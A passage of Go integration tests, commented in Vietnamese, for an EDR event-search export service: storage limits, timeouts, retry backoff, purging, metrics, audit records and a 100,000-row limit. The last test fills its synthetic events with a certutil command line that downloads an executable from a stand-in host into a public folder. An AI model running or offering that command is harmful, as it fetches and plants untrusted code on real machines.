		req.Actor, req.Format = savedActor("an", "soc_analyst"), "csv"
		_, err := lab.srv.CreateExport(t.Context(), req)
		require.Equal(t, codes.InvalidArgument, status.Code(err), name)
		out, err := lab.srv.ListExports(t.Context(), &es.ListExportsRequest{Actor: req.GetActor()})
		require.NoError(t, err)
		require.Empty(t, out.GetItems(), name)
	}
}

// retryNow tua hết thời gian hoãn của mọi việc đang chờ thử lại.
func retryNow(t *testing.T) {
	t.Helper()
	_, err := eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET claimed_until = now() - interval '1 second' WHERE claim_id IS NULL`)
	require.NoError(t, err)
}

func TestExportStopsWhenStorageIsFull(t *testing.T) {
	lab := newExportLab(t)
	an, binh := savedActor("an", "soc_analyst"), savedActor("binh", "soc_analyst")
	lab.at(t, time.Minute, "x.exe")
	kept, err := lab.create(t, an, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))

	lab.srv.ServeExports(eventsearch.ExportConfig{Holds: fixedHolds(noHolds()), MaxBytes: 10}) // Tệp của an đã quá.
	_, err = lab.create(t, binh, "", "csv")
	requireReason(t, err, codes.ResourceExhausted, "EXPORT_STORAGE_FULL")
	_, err = lab.cancel(t, an, kept.GetJobId()) // Xoá tệp thì có chỗ.
	require.NoError(t, err)
	job, err := lab.create(t, binh, "", "csv")
	require.NoError(t, err)

	// Nhận việc lúc còn chỗ, nhưng tệp của nó không vừa: hỏng, không ghi quá trần.
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	failed := lab.job(t, binh, job.GetJobId())
	require.Equal(t, "failed", failed.GetState())
	require.Equal(t, "EXPORT_STORAGE_FULL", failed.GetReason())
	require.Zero(t, exportChunks(t, job.GetJobId()))
}

func TestExportTimesOut(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	lab.at(t, time.Minute, "x.exe")
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	_, err = eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET started_at = now() - interval '31 minutes' WHERE job_id = $1`, job.GetJobId())
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	failed := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "failed", failed.GetState())
	require.Equal(t, "EXPORT_TIMEOUT", failed.GetReason())
}

// Phạm vi chặn đã lưu mà không đọc lại được thì lần nhận nào cũng hỏng y như vậy: việc
// phải hỏng ngay, không được nhận mãi.
func TestExportFailsAJobItCannotReadBack(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	lab.at(t, time.Minute, "x.exe")
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	_, err = eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET holds = '[{"first_seq": 0}]' WHERE job_id = $1`, job.GetJobId())
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	failed := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "failed", failed.GetState())
	require.Equal(t, "EXPORT_FAILED", failed.GetReason())
}

// Lượt dọn không chờ việc đang chạy: một việc kéo dài 30 phút không được giữ tệp quá hạn
// lại, vì chúng vẫn tính vào trần dung lượng (LLD 9.9 mục 8.4).
func TestExportPurgesWhileAJobRuns(t *testing.T) {
	lab := newExportLab(t)
	an, binh := savedActor("an", "soc_analyst"), savedActor("binh", "soc_analyst")
	lab.at(t, time.Minute, "x.exe")
	old, err := lab.create(t, an, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	_, err = lab.create(t, binh, "", "csv")
	require.NoError(t, err)

	running := make(chan struct{})
	var once sync.Once
	exporter := lab.srv.NewExporter(eventsearch.ExportOptions{PurgeEvery: 50 * time.Millisecond,
		Holds: func(ctx context.Context) (eventread.Holds, error) { // Việc đứng ở đây tới khi worker bị dừng.
			once.Do(func() { close(running) })
			<-ctx.Done()
			return eventread.Holds{}, ctx.Err()
		}})
	ctx, cancel := context.WithCancel(t.Context())
	var worker sync.WaitGroup
	defer worker.Wait()
	defer cancel()
	worker.Go(func() { exporter.Run(ctx) })
	select {
	case <-running:
	case <-time.After(30 * time.Second):
		t.Fatal("worker không nhận việc")
	}

	_, err = eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET expires_at = now() - interval '1 second' WHERE job_id = $1`, old.GetJobId())
	require.NoError(t, err)
	require.Eventually(t, func() bool { // Chạy ở goroutine khác, nên không dùng require bên trong.
		var n int
		err := eventSearchRuntimeDB.QueryRowContext(ctx, `SELECT count(*) FROM export_chunk WHERE job_id = $1`, old.GetJobId()).Scan(&n)
		return err == nil && n == 0
	}, 5*time.Second, 50*time.Millisecond)
}

func TestExportRetriesLaterAndLaterThenGivesUp(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	lab.at(t, time.Minute, "x.exe")
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	broken := eventsearch.ExportOptions{Holds: func(context.Context) (eventread.Holds, error) {
		return eventread.Holds{}, errors.New("Agent Management không trả lời")
	}}
	attempt := func() (bool, error) { return lab.srv.NewExporter(broken).RunOne(t.Context()) }
	wait := func() time.Duration {
		var seconds float64
		require.NoError(t, eventSearchOwnerDB.QueryRowContext(t.Context(),
			`SELECT extract(epoch FROM claimed_until - clock_timestamp()) FROM export_job WHERE job_id = $1`, job.GetJobId()).Scan(&seconds))
		return time.Duration(seconds * float64(time.Second))
	}

	for attemptNo, want := range []time.Duration{time.Second, 2 * time.Second, 4 * time.Second} {
		finished, err := attempt()
		require.Error(t, err, "lần %d", attemptNo+1)
		require.False(t, finished)
		require.InDelta(t, want.Seconds(), wait().Seconds(), 0.5)
		require.False(t, lab.run(t, eventsearch.ExportOptions{}), "chưa tới giờ thử lại")
		retryNow(t)
	}
	_, err = eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET failures = 19 WHERE job_id = $1`, job.GetJobId())
	require.NoError(t, err)
	finished, err := attempt() // Lần lỗi thứ 20.
	require.Error(t, err)
	require.False(t, finished)
	require.InDelta(t, 30, wait().Seconds(), 1, "hoãn dài nhất 30 giây")
	retryNow(t)
	finished, err = attempt() // Lần thứ 21.
	require.Error(t, err)
	require.True(t, finished)
	failed := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "failed", failed.GetState())
	require.Equal(t, "EXPORT_UNAVAILABLE", failed.GetReason())
}

func TestExportPurgeRemovesExpiredJobs(t *testing.T) {
	lab := newExportLab(t)
	an, binh := savedActor("an", "soc_analyst"), savedActor("binh", "soc_analyst")
	lab.at(t, time.Minute, "x.exe")
	old, err := lab.create(t, an, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	lab.srv.ServeExports(eventsearch.ExportConfig{Holds: fixedHolds(noHolds()), TTL: time.Hour})
	recent, err := lab.create(t, binh, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	require.WithinDuration(t, time.Now().Add(time.Hour), lab.job(t, binh, recent.GetJobId()).GetExpiresAt().AsTime(), time.Minute)
	waiting, err := lab.create(t, an, "", "csv")
	require.NoError(t, err)

	_, err = eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET expires_at = now() - interval '1 second' WHERE job_id = $1`, old.GetJobId())
	require.NoError(t, err)
	removed, err := lab.srv.NewExporter(eventsearch.ExportOptions{}).Purge(t.Context())
	require.NoError(t, err)
	require.EqualValues(t, 1, removed)
	require.Zero(t, exportChunks(t, old.GetJobId()))
	require.Positive(t, exportChunks(t, recent.GetJobId()))
	require.Equal(t, "queued", lab.job(t, an, waiting.GetJobId()).GetState(), "việc chưa kết thúc không bao giờ bị dọn")
}

func TestExportMetricsShowJobsByStateAndBytesKept(t *testing.T) {
	lab := newExportLab(t)
	an, binh := savedActor("an", "soc_analyst"), savedActor("binh", "soc_analyst")
	lab.at(t, time.Minute, "x.exe")
	_, err := lab.create(t, an, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	_, err = lab.create(t, binh, "", "csv")
	require.NoError(t, err)

	registry := prometheus.NewRegistry()
	require.NoError(t, registry.Register(lab.srv.ExportCollector(slog.New(slog.DiscardHandler))))
	families, err := registry.Gather()
	require.NoError(t, err)
	values := map[string]float64{}
	for _, family := range families {
		for _, m := range family.GetMetric() {
			key := family.GetName()
			for _, label := range m.GetLabel() {
				key += "{" + label.GetValue() + "}"
			}
			values[key] = m.GetGauge().GetValue()
		}
	}
	// Đủ cả năm trạng thái, kể cả đang bằng 0, để cảnh báo không bị mất chuỗi.
	require.Equal(t, 1.0, values["edr_event_export_jobs{done}"])
	require.Equal(t, 1.0, values["edr_event_export_jobs{queued}"])
	for _, state := range []string{"running", "failed", "cancelled"} {
		value, ok := values["edr_event_export_jobs{"+state+"}"]
		require.True(t, ok, state)
		require.Zero(t, value, state)
	}
	require.Positive(t, values["edr_event_export_stored_bytes"])
}

// exportAudits đếm bản ghi kiểm toán thành công của actor cho một lượt xuất.
func exportAudits(t *testing.T, actor *am.AdminActor, action, jobID string) int {
	t.Helper()
	var n int
	require.NoError(t, eventSearchOwnerDB.QueryRowContext(t.Context(), `
		SELECT count(*) FROM audit_events
		WHERE actor_id = $1 AND action = $2 AND object_id = $3 AND object_type = 'export' AND outcome = 'success'
		  AND details ? 'query' AND details ? 'from' AND details ? 'to' AND details ? 'format'
		  AND (action = 'events.export' OR details ? 'rows')`, // Lúc tạo chưa biết số sự kiện.
		actor.GetUserId(), action, jobID).Scan(&n))
	return n
}

// exportChunks đếm mảnh tệp còn giữ của một lượt xuất.
func exportChunks(t *testing.T, jobID string) int {
	t.Helper()
	var n int
	require.NoError(t, eventSearchRuntimeDB.QueryRowContext(t.Context(), `SELECT count(*) FROM export_chunk WHERE job_id = $1`, jobID).Scan(&n))
	return n
}

// Worker xuất tệp không đi kèm lời gọi nào của người dùng, nên Event Search tự hỏi Agent
// Management phạm vi đang bị chặn bằng cặp khoá client riêng. Cặp đó không gọi được gì
// khác.
func TestEventSearchClientPairOnlyReadsUplinkHolds(t *testing.T) {
	dir := t.TempDir()
	require.NoError(t, agentmanagement.ProvisionInternalCA(t.TempDir(), dir, time.Now()))
	load := func(service string, sub ...string) *mtls.Identity {
		t.Helper()
		from := filepath.Join(append([]string{dir, service}, sub...)...)
		identity, err := mtls.Load(filepath.Join(from, "ca.crt"), filepath.Join(from, "tls.crt"), filepath.Join(from, "tls.key"), service)
		require.NoError(t, err)
		return identity
	}
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	server := agentmanagement.NewGRPCServer(sharedDB, nil, load(mtls.AgentManagement), agentmanagement.ServerOptions{Log: slog.New(slog.DiscardHandler)})
	served := make(chan error, 1)
	go func() { served <- server.Serve(listener) }()
	t.Cleanup(func() {
		server.Stop()
		require.NoError(t, <-served)
	})
	conn, err := load(mtls.EventSearch, mtls.ClientPairDir).Dial(listener.Addr().String(), mtls.AgentManagement)
	require.NoError(t, err)
	t.Cleanup(func() { require.NoError(t, conn.Close()) })
	client := am.NewAgentAdministrationServiceClient(conn)

	_, err = eventsearch.UplinkHolds(client, time.Now)(t.Context())
	require.NoError(t, err)
	_, err = client.ListMachines(t.Context(), &am.ListMachinesRequest{})
	require.Equal(t, codes.PermissionDenied, status.Code(err), "lỗi: %v", err)
}

// Trần thật của một tệp (Đ4): 100.000 sự kiện thì xuất đủ, thêm một sự kiện thì việc
// hỏng và không mảnh nào còn lại.
func TestExportAtTheRealRowLimit(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	base := time.Now().UTC().Truncate(time.Second).Add(-2 * time.Hour)
	const limit, perInsert = 100_000, 20_000
	for from := 0; from < limit; from += perInsert {
		rows := make([]scanRow, 0, perInsert)
		for i := from; i < from+perInsert; i++ {
			at := formatStoreTime(base.Add(time.Duration(i) * time.Millisecond))
			rows = append(rows, lab.process(t, `certutil -urlcache -f http://vi-du/a.exe C:\Users\Public\a.exe`, func(r *scanRow) {
				r.Time, r.ReceivedAt, r.IngestTime = at, at, at
			}))
		}
		lab.put(t, rows...)
	}
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	started := time.Now()
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	t.Logf("xuất %d sự kiện trong %s", limit, time.Since(started))
	done := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "done", done.GetState(), done.GetReason())
	require.EqualValues(t, limit, done.GetRowCount())
	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	rows := csvRows(t, file)
	require.Len(t, rows, limit+1)
	seen := make(map[string]bool, limit)
	for i, row := range rows[1:] {
		require.False(t, seen[row[15]], "dòng %d lặp sự kiện", i)
		seen[row[15]] = true
		if i > 0 {
			require.GreaterOrEqual(t, rows[i][0], row[0], "mới nhất trước")
		}
	}

	lab.at(t, time.Hour, "them mot")
	over, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	failed := lab.job(t, actor, over.GetJobId())
	require.Equal(t, "failed", failed.GetState())
	require.Equal(t, "EXPORT_TOO_LARGE", failed.GetReason())
	require.Zero(t, exportChunks(t, over.GetJobId()))
}
